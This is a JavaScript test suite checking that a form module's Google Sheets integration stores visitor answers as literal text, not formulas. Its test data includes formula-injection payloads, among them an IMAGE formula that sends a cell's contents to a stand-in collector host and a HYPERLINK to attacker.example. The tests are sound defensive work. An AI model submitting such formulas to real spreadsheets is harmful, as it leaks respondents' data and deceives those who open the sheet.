const assert = require('assert').strict;
const googleModule = require('../index.js');

// Form answers come from anonymous visitors. They must reach the spreadsheet
// as literal values, never as formulas (GHSA-x9vf-rv5q-q6hm).

describe('Google Sheets submissions: formulas in answers', function () {

  // The module's methods, with the Google Sheets client replaced by a stub
  // that records appended rows and reports a header row of `columns`
  function create(columns) {
    const appended = [];
    const self = {
      options: {},
      apos: {
        util: {
          error() {},
          warn() {}
        },
        notify: async () => {}
      },
      emit: async () => {},
      logError(...args) {
        throw new Error(args.join(' '));
      },
      sheets: {
        spreadsheets: {
          values: {
            get: async () => ({ data: { values: [ columns ] } }),
            update: async () => ({ data: {} }),
            append: async (options) => {
              appended.push(options);
              return { data: {} };
            }
          }
        }
      }
    };
    Object.assign(self, googleModule.methods(self));
    return {
      self,
      appended
    };
  }

  async function submit(answer) {
    const { self, appended } = create([ 'answer' ]);
    await self.sendToGoogle({}, {
      googleSheetSubmissions: true,
      googleSpreadsheetId: 'spreadsheet',
      googleSheetName: 'Responses'
    }, { answer });
    assert.equal(appended.length, 1);
    const [ { valueInputOption, resource } ] = appended;
    return {
      valueInputOption,
      cell: resource.values[0][0]
    };
  }

  // Would Google Sheets parse this cell as a formula?
  function isFormula({ valueInputOption, cell }) {
    if (valueInputOption === 'RAW') {
      return false;
    }
    assert.equal(valueInputOption, 'USER_ENTERED');
    return /^[=+\-@]/.test(cell.trimStart()) && !/^[+-]?(\d+\.?\d*|\.\d+)$/.test(cell);
  }

  // The text Google Sheets shows for this cell
  function shown({ valueInputOption, cell }) {
    if ((valueInputOption === 'USER_ENTERED') && cell.startsWith('\'')) {
      return cell.substring(1);
    }
    return cell;
  }

  const formulas = [
    '=1+1',
    '=IMAGE("https://collector.invalid/c?d="&ENCODEURL(B2))',
    '=HYPERLINK("https://attacker.example","Click")',
    '+1+1',
    '-1+A1',
    '@SUM(A1:A9)',
    '\t=1+1',
    '\r=1+1',
    '\n=1+1',
    ' =1+1'
  ];

  for (const formula of formulas) {
    it(`stores ${JSON.stringify(formula)} literally`, async function () {
      const result = await submit(formula);
      assert(!isFormula(result), `${JSON.stringify(result.cell)} is a formula`);
      assert.equal(shown(result), formula);
    });
  }

  it('stores ordinary text unchanged', async function () {
    const result = await submit('ordinary text answer');
    assert.equal(shown(result), 'ordinary text answer');
  });

  it('stores an email address unchanged', async function () {
    const result = await submit('person@example.com');
    assert.equal(shown(result), 'person@example.com');
  });

  it('leaves numbers and dates for Google Sheets to type as before', async function () {
    for (const value of [ '42', '-5', '+3.5', '3.', '.5', '-.5', '007', '2026-11-18' ]) {
      const result = await submit(value);
      assert.deepEqual(result, {
        valueInputOption: 'USER_ENTERED',
        cell: value
      });
    }
  });

  it('checks a long answer that starts like a number in linear time', async function () {
    const answer = `-${'0'.repeat(100000)}x`;
    const start = Date.now();
    const result = await submit(answer);
    const elapsed = Date.now() - start;
    assert(elapsed < 500, `took ${elapsed}ms`);
    assert.equal(shown(result), answer);
  });

  it('neutralizes formulas in every column, including new ones', async function () {
    const { self, appended } = create([ 'first' ]);
    await self.sendToGoogle({}, {
      googleSheetSubmissions: true,
      googleSpreadsheetId: 'spreadsheet',
      googleSheetName: 'Responses'
    }, {
      first: '=1+1',
      second: [ '=2+2', 'b' ]
    });
    const [ { valueInputOption, resource } ] = appended;
    for (const cell of resource.values[0]) {
      assert(!isFormula({
        valueInputOption,
        cell
      }), `${JSON.stringify(cell)} is a formula`);
    }
  });
});
